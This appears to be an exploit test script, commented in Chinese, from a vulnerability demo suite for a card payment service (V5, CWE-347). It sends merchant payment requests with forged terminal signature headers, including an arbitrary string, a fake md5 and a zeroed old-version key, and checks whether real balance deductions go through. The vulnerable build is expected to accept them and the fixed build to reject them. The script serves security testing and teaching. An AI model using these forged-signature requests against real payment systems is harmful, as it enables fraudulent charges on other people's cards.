#!/usr/bin/env bash
# V5 签名校验缺失（CWE-347）
# 攻击思路：不掌握终端密钥，伪造三种签名头去发消费扣款。
# 判据：vuln 三种全部 200 并真扣钱；fixed 全部 401/403。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

echo "== V5 签名校验缺失 =="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"
echo "终端号     : T0001（真实密钥在服务端，攻击者拿不到）"
ensure_balance "$CARD" 1000
hr

try_sign() { # $1=标签 $2=签名头值（空表示不带头）
  local label="$1" sign="$2" code resp before after delta
  code=$(curl -s "$BASE/api/cards/$CARD/pay-code" -H "Authorization: Bearer $TOKEN" | json_get payCode)
  before=$(balance_of "$CARD")
  if [ -z "$sign" ]; then
    resp=$(curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
      -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
      -d "{\"payCode\":\"$code\",\"amountCent\":100,\"terminalNo\":\"T0001\"}")
  else
    resp=$(curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
      -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
      -H "X-Term-Sign: $sign" \
      -d "{\"payCode\":\"$code\",\"amountCent\":100,\"terminalNo\":\"T0001\"}")
  fi
  after=$(balance_of "$CARD")
  delta=$((after - before))
  if echo "$resp" | grep -q '"status":"PAID"'; then
    echo "  [$label] 签名头=${sign:-（无）} → 扣款成功，余额变化 $(yuan "$delta") 元"
  else
    echo "  [$label] 签名头=${sign:-（无）} → 被拒绝：$(echo "$resp" | head -c 120)"
  fi
}

try_sign "任意字符串" "sign=x"
try_sign "伪 md5"    "sign=md5:deadbeefdeadbeefdeadbeefdeadbeef"
try_sign "旧版本密钥" "version=v0,sign=0000000000000000000000000000000000000000000000000000000000000000"
try_sign "空签名"    ""

hr
echo ">>> vuln 版应至少有一种伪造签名通过并真实扣款；"
echo ">>> fixed 版全部拒绝（HMAC-SHA256 + 密钥版本校验，见 SignService）。"